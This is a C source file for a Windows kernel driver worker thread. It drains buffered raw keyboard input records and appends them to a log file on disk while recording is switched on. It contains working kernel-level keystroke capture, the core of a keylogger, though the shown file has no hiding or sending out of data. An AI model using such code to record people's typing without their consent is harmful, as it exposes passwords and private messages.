// log_writer.c — Worker thread; drains the ring buffer to disk at PASSIVE_LEVEL.
//
// Wakes on WorkerEvent (data ready or START/STOP signal) or StopEvent (unload).
// Opens the log file lazily when recording starts; closes when it stops, so
// a usermode reader can finalize the previous capture.

#include "common.h"

#define KLOG_DRAIN_BATCH 256

static HANDLE OpenLogFile(VOID);

VOID
KlogWorkerThread(_In_ PVOID StartContext)
{
    UNREFERENCED_PARAMETER(StartContext);

    HANDLE          logHandle = NULL;
    PVOID           waitObjects[2] = { &g_WorkerEvent, &g_StopEvent };
    KEYBOARD_INPUT_DATA scratch[KLOG_DRAIN_BATCH];

    for (;;) {
        NTSTATUS waitStatus = KeWaitForMultipleObjects(
            2,
            waitObjects,
            WaitAny,
            Executive,
            KernelMode,
            FALSE,
            NULL,
            NULL
        );
        BOOLEAN stopRequested = (waitStatus == STATUS_WAIT_1);

        // Open the log file lazily on first START.
        if (!logHandle && InterlockedCompareExchange(&g_Recording, 1, 1) == 1) {
            logHandle = OpenLogFile();
        }

        // Drain everything available, batching writes.
        for (;;) {
            ULONG n = KlogRingDrain(g_Ring, scratch, KLOG_DRAIN_BATCH);
            if (n == 0) {
                break;
            }
            if (logHandle) {
                IO_STATUS_BLOCK ioStatus;
                NTSTATUS writeStatus = ZwWriteFile(
                    logHandle,
                    NULL,                              // Event
                    NULL, NULL,                        // ApcRoutine, ApcContext
                    &ioStatus,
                    scratch,
                    n * sizeof(KEYBOARD_INPUT_DATA),
                    NULL,                              // ByteOffset (append mode)
                    NULL                               // Key
                );
                // Best-effort: a write failure (disk full, etc.) is not fatal.
                // A future enhancement: surface failure counts via an IOCTL.
                UNREFERENCED_PARAMETER(writeStatus);
            }
            // If logHandle is NULL we drop the records silently — keeps the
            // ring from filling up if the file couldn't be opened.
        }

        // If recording was just stopped, close the file so the reader can
        // see all data flushed and a fresh START will reopen.
        if (logHandle && InterlockedCompareExchange(&g_Recording, 0, 0) == 0) {
            ZwClose(logHandle);
            logHandle = NULL;
        }

        if (stopRequested) {
            break;
        }
    }

    if (logHandle) {
        ZwClose(logHandle);
    }
    PsTerminateSystemThread(STATUS_SUCCESS);
}

static HANDLE
OpenLogFile(VOID)
{
    UNICODE_STRING    path;
    OBJECT_ATTRIBUTES oa;
    IO_STATUS_BLOCK   ioStatus;
    HANDLE            handle = NULL;

    RtlInitUnicodeString(&path, KLOG_LOG_PATH);
    InitializeObjectAttributes(
        &oa,
        &path,
        OBJ_KERNEL_HANDLE | OBJ_CASE_INSENSITIVE,
        NULL,
        NULL
    );

    NTSTATUS status = ZwCreateFile(
        &handle,
        FILE_APPEND_DATA | SYNCHRONIZE,
        &oa,
        &ioStatus,
        NULL,                                       // AllocationSize
        FILE_ATTRIBUTE_NORMAL,
        FILE_SHARE_READ,                            // allow tail-reading
        FILE_OPEN_IF,                               // create or open
        FILE_SYNCHRONOUS_IO_NONALERT | FILE_NON_DIRECTORY_FILE,
        NULL,                                       // EaBuffer
        0                                           // EaLength
    );

    return NT_SUCCESS(status) ? handle : NULL;
}
